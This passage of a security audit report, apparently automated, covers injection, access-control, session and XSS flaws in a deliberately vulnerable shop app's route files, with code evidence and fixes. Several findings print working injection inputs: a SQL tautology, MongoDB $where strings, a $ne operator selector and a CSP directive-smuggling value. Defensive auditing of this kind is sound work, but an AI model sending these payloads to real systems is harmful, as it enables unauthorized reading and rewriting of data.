- **Explanation**: The HMAC hex digest of the supplied answer is compared to the stored digest with `===`, which short-circuits on the first mismatched character. Timing side channels let an attacker recover the expected HMAC byte-by-byte, materially reducing the number of guesses needed to crack the security answer (especially combined with the missing rate limiting above). A constant-time comparison (e.g., `crypto.timingSafeEqual`) should be used.

### [LOW] Full user record serialized in the response
- **File**: `routes/resetPassword.ts:46`
- **CWE**: CWE-200
- **Evidence**:
```
res.json({ user: updatedUser })
```
- **Explanation**: `updatedUser` is the full `UserModel` instance, so every attribute of the user record (id, email, role, and internal fields such as the password field as serialized by the model) is sent to the client. The response should project the minimal fields needed; instead, it discloses the user's full record to anyone able to pass the security-answer check.

### [LOW] Existing sessions not invalidated on password change
- **File**: `routes/resetPassword.ts:44-46`
- **CWE**: CWE-613
- **Evidence**:
```
const updatedUser = await user.update({ password: newPassword })
verifySecurityAnswerChallenges(updatedUser, answer)
res.json({ user: updatedUser })
```
- **Explanation**: The password is reset with no token/session revocation, no logout of other active sessions, and no invalidation of previously issued credentials. After a reset (legitimate or attacker-driven), any existing sessions/JWTs remain valid, so access is not actually cut off and the reset does not restore a clean security posture.

### [LOW] Handler can leave the request hanging (no response sent)
- **File**: `routes/resetPassword.ts:42-47`
- **CWE**: CWE-703
- **Evidence**:
```
const user = await UserModel.findByPk(data.UserId)
if (user) {
  const updatedUser = await user.update({ password: newPassword })
  verifySecurityAnswerChallenges(updatedUser, answer)
  res.json({ user: updatedUser })
}
```
- **Explanation**: If `findByPk` returns nothing (e.g., an orphaned security answer whose `UserId` no longer references a user), the `if (user)` branch is skipped and the handler returns without sending a response or calling `next()`. The request hangs until the server times out, tying up connections and allowing easy degradation of the endpoint. A default `else` branch (401 or 404) is required.

## routes/search.ts

### [SEVERITY] CRITICAL SQL Injection in product search query
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```ts
let criteria: any = req.query.q === 'undefined' ? '' : req.query.q ?? ''
criteria = (criteria.length <= 200) ? criteria : criteria.substring(0, 200)
models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`)
```
- **Explanation**: The `q` query parameter is interpolated directly into a raw SQL string (both in the LIKE clauses and elsewhere in the statement). The length check (max 200 chars) does not sanitize or parameterize input, so an attacker can break out of the string literal and inject arbitrary SQL — e.g. `?q=' OR '1'='1` or a union/subquery payload to read the entire `Products` table, and (per the in-code challenge logic) to exfiltrate user credentials and `sqlite_master` schema definitions. The returned `res.json(...)` output and the challenge-detection logic both process attacker-controlled query results, making data exfiltration straightforward. Because no authentication or authorization is enforced on this path, any unauthenticated user can exploit it, leading to full database read compromise (and potential destructive queries depending on driver/database permissions). The vulnerable pattern is also duplicated by the challenge-checking logic that trusts the raw data. Fix by using parameterized queries (e.g. `WHERE name LIKE ?` / escaping) or a query builder instead of string concatenation.

## routes/showProductReviews.ts

### [HIGH] NoSQL `$where` injection via unsanitized user input (arbitrary server-side JavaScript)

- **File**: `routes/showProductReviews.ts:31` (used at `routes/showProductReviews.ts:36`)
- **CWE**: CWE-943 (Improper Neutralization of Special Elements in Data Query Logic / NoSQL Injection); also CWE-94 (Code Injection)
- **Evidence**:
```ts
    const id = !utils.isChallengeEnabled(challenges.noSqlCommandChallenge) ? Number(req.params.id) : utils.trunc(req.params.id, 40)
    ...
    db.reviewsCollection.find({ $where: 'this.product == ' + id })
```
- **Explanation**: When the `noSqlCommandChallenge` is enabled, `req.params.id` is passed through only `utils.trunc(..., 40)`, which merely truncates the string to 40 characters — it does not escape or validate anything. The result is concatenated directly into a MongoDB `$where` expression, which executes server-side JavaScript in the query context. An attacker can supply e.g. `1 || 1 == 1 || this.product ==` (well under 40 chars) to return all reviews regardless of product, or use arbitrary JavaScript (comparison/logic expressions, the `sleep()` helper, other JS constructs available in the query context) to bypass the product scoping and extract review data belonging to other products / arbitrary documents. The "truncation" is an ineffective mitigation: a working exploit needs far fewer than 40 characters and the cap is easily extended with shorter idioms. The mitigation `Number(req.params.id)` is only used on the non-challenge path, so the vulnerable code path is the default behavior for an enabled deployment. Impact: unauthenticated data disclosure across tenants/products and arbitrary code-ish execution in the `$where` sandbox; combined with the uncapped-per-request `sleep()` (capped only at 2 s per call, but callable repeatedly), it also provides a lightweight denial-of-service primitive. The fix is to never build `$where` by string concatenation — use a parameterized equality (`{ product: Number(req.params.id) }` with proper validation and range checks) or a typed query builder, and never concatenate user input into executable expressions.

## routes/trackOrder.ts

### [HIGH] NoSQL/JavaScript injection via unsanitized `$where` concatenation

- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-94

- **Evidence**:
```ts
const id = !utils.isChallengeEnabled(challenges.reflectedXssChallenge) ? String(req.params.id).replace(/[^\w-]+/g, '') : utils.trunc(req.params.id, 60)
...
db.ordersCollection.find({ $where: `this.orderId === '${id}'` }).then((order: any) => {
```

- **Explanation**: When the `reflectedXssChallenge` is enabled, the `id` parameter is not sanitized at all (only truncated to 60 chars) and is interpolated directly into a `$where` query string. MongoDB evaluates `$where` as JavaScript server-side, so an attacker controls the injected code, e.g. `?id=x' || true; //` (or any JS expression) yields `$where: this.orderId === 'x' || true; //'`, which matches every order in the collection. The full query result is then returned via `res.json(result)` alongside other order data, exposing order information to an unauthenticated caller. The only sanitization branch (stripping everything except `\w` and `-`) is deliberately bypassed whenever the challenge flag is on, so the vulnerable path is intentionally reachable. The fix is to never interpolate user input into `$where` — use an equality match (`{ orderId: id }`) with the challenge/reflection handling isolated, or a properly parameterized query.

## routes/updateProductReviews.ts

### [HIGH] NoSQL injection in review update enabling mass modification
- **File**: `routes/updateProductReviews.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```
      db.reviewsCollection.update( // vuln-code-snippet neutral-line forgedReviewChallenge
        { _id: req.body.id }, // vuln-code-snippet vuln-line noSqlReviewsChallenge forgedReviewChallenge
        { $set: { message: req.body.message } },
        { multi: true } // vuln-code-snippet vuln-line noSqlReviewsChallenge
```
- **Explanation**: `req.body.id` is used directly as the MongoDB query selector without type validation, and `multi: true` allows every matching document to be updated. An attacker who controls the request body can send `{ "id": { "$ne": null }, "message": "<text>" }` (or `{ "id": { "$gt": "" } }` etc.), causing every review in the `reviews` collection to be rewritten. This is a full content-integrity compromise (e.g., all product reviews rewritten to attacker-chosen text), not just the single intended document. The same applies to the `$where`/operator injection vector since the driver supports arbitrary operators in the selector.

### [HIGH] Missing authentication and authorization on review modification
- **File**: `routes/updateProductReviews.ts:14`
- **CWE**: CWE-862
- **Evidence**:
```
  return (req: Request, res: Response, next: NextFunction) => {
      const user = security.authenticatedUsers.from(req) // vuln-code-snippet vuln-line forgedReviewChallenge
      db.reviewsCollection.update( // vuln-code-snippet neutral-line forgedReviewChallenge
        { _id: req.body.id },
```
- **Explanation**: No authentication check or ownership check is performed before the database write. `user` is only used to evaluate the `forgedReviewChallenge` after the update has already been applied. Any request — authenticated or anonymous — can therefore update any review by its `_id`, regardless of who authored it, directly enabling the "forged review" scenario (rewriting another user's review). This is broken access control: the endpoint exposes a destructive write with no access-control gate.

### [LOW] Internal error object returned to the client
- **File**: `routes/updateProductReviews.ts:27`
- **CWE**: CWE-209
- **Evidence**:
```
        }, (err: unknown) => {
          res.status(500).json(err)
        })
```
- **Explanation**: A raw database/driver error is serialized and returned to the caller. This can leak internal details (collection names, query/selector contents, driver/stack information) that aid an attacker in crafting further injection or ID-enumeration attempts.

## routes/updateUserProfile.ts

### [MEDIUM] Session cookie set without `httpOnly`, `secure`, or `sameSite`
- **File**: `routes/updateUserProfile.ts:42`
- **CWE**: CWE-1004 (Sensitive Cookie Without HttpOnly); also CWE-614 (Secure attribute missing)
- **Evidence**:
```
        res.cookie('token', updatedToken)
```
- **Explanation**: The authentication token is written via `res.cookie('token', ...)` with no attributes. Because `httpOnly` is omitted, any JavaScript executing in the page (e.g., via any XSS in the app) can read `document.cookie` and exfiltrate the live session token, letting an attacker impersonate the logged-in user. The cookie is also issued without `secure` (transmitted over plain HTTP if the app is served on a non-TLS interface) and without `sameSite`, weakening its protection against cross-site requests.

### [MEDIUM] State-changing endpoint performs no CSRF validation
- **File**: `routes/updateUserProfile.ts:38`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
        const savedUser = await user.update({ username: req.body.username })
        const userWithStatus = utils.queryResultToJson(savedUser)
        const updatedToken = security.authorize(userWithStatus)
        security.authenticatedUsers.put(updatedToken, userWithStatus)
        res.cookie('token', updatedToken)
```
- **Explanation**: This route changes the user's profile (username) based solely on the presence of the `token` cookie. There is no CSRF token/synchronizer token, no `Origin`/`Referer` validation that gates the request, and no confirmation requirement. The only `origin`/`referer` inspection (lines 31–36) is used to award the CSRF challenge, not to block anything — the write happens regardless. An attacker page can submit a cross-site POST (form or fetch) to the profile endpoint and silently rewrite the victim's username (or tamper with their profile) without any user interaction beyond navigating to the attacker's page, especially in browsers where the default SameSite handling is weak.

### [LOW] Old session token is never revoked after profile update
- **File**: `routes/updateUserProfile.ts:41`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
        const updatedToken = security.authorize(userWithStatus)
        security.authenticatedUsers.put(updatedToken, userWithStatus)
```
- **Explanation**: A new token is generated and stored in `security.authenticatedUsers`, and the cookie is overwritten with it, but the previous token is never deleted. Any previously issued token (e.g., a stolen or captured one) remains fully valid for the rest of the process lifetime, so the token rotation here does not actually invalidate the old session. Stale/compromised tokens should be removed alongside issuing the replacement.

## routes/userProfile.ts

### [HIGH] Server-side code execution via `eval()` on user-controlled username
- **File**: `routes/userProfile.ts:65`
- **CWE**: CWE-95
- **Evidence**:
```
if (username?.match(/#{(.*)}/) !== null) {
  req.app.locals.abused_ssti_bug = true
  const code = username?.substring(2, username.length - 1)
  try {
    if (!code) {
      throw new Error('Username is null')
    }
    username = eval(code) // eslint-disable-line no-eval
  } catch (err) {
    username = '\\' + username
  }
}
```
- **Explanation**: The username is the attacker-controlled value stored on the user record (set via profile updates). When `usernameXssChallenge` is enabled, any authenticated user whose username matches `/#{(.*)}/` causes the server to `eval()` the substring as server-side JavaScript. This gives arbitrary code execution in the Node.js process (read files, access DB, pivot to other endpoints). The only guard is the challenge-enabled flag, which is a configuration/feature toggle, not a security control — and the route sets `script-src 'unsafe-eval'` precisely so the payload can run.

### [MEDIUM] Content-Security-Policy header injection via attacker-controlled `profileImage`
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-74
- **Evidence**:
```
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: `profileImage` comes from the user record (attacker-controlled via profile editing) and is interpolated verbatim into the `Content-Security-Policy` header without validation or escaping. An attacker can set `profileImage` to a value containing CSP directive syntax (e.g. `x; script-src 'unsafe-inline'` or arbitrary directives such as `base-uri`, `default-src`) so the browser processes an attacker-chosen policy instead of the intended one. This neutralizes the protection the header is meant to provide (e.g. allows inline scripts and wider sources), which is also the mechanism the `usernameXssChallenge` check at line 94 expects to detect.

### [MEDIUM] User-controlled username rendered unescaped into the Pug template when challenge is enabled
- **File**: `routes/userProfile.ts:73`
- **CWE**: CWE-79
- **Evidence**:
```
if (username) {
  template = template.replace(/_username_/g, username)
}
...
const fn = pug.compile(template)
...
res.send(fn(user))
```
- **Explanation**: When `usernameXssChallenge` is enabled, the (possibly eval-processed) username is inserted raw into the Pug source via `String.prototype.replace` and then compiled and rendered with the user object; only the disabled branch escapes it (`'#{username}'`). A username containing Pug/HTML markup is therefore rendered unescaped into the response body, giving stored/reflected XSS for the affected session (and anywhere the stored username is re-rendered). The challenge-solve check at line 94 confirms this render result is what the app expects the attacker to exploit — it is not a trusted rendering path.

## server.ts


